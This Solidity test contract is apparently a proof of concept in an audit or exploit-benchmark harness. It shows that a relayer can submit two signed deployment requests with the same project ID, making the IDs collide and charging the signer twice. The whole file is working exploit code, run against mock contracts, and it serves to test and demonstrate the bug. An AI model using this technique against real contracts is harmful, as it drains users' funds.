// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        uint256 cost = 100e18;
        mockToken.mint(signer, 1000e18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        vm.startPrank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        bytes32 pid = keccak256("colliding-project");
        string memory base64Proposal = "base64-proposal";
        string memory serverURL1 = "https://relayer.example/one";
        string memory serverURL2 = "https://relayer.example/two";
        address privateWorker = address(0);

        bytes32 digest1 = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL1);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(pk, digest1);
        bytes memory sig1 = abi.encodePacked(r1, s1, v1);

        bytes32 digest2 = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL2);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(pk, digest2);
        bytes memory sig2 = abi.encodePacked(r2, s2, v2);

        uint256 balBefore = mockToken.balanceOf(signer);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(
            pid, base64Proposal, privateWorker, serverURL1, address(mockToken), sig1
        );

        bytes32 req2;
        bool secondSucceeded;
        try blueprint.createAgentWithTokenWithSig(
            pid, base64Proposal, privateWorker, serverURL2, address(mockToken), sig2
        ) returns (bytes32 r) {
            req2 = r;
            secondSucceeded = true;
        } catch {}
        vm.stopPrank();

        assertTrue(secondSucceeded, "second colliding WithSig request reverted");
        assertEq(req1, req2, "request IDs did not collide");

        uint256 balAfter = mockToken.balanceOf(signer);
        assertEq(balBefore - balAfter, cost * 2, "signer did not pay twice");

        _impact("victim_loss", cost);
        _impact("funds_at_risk", cost);
        _impact("locked_amount", cost);
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_specific_timing", 1);
    }
}
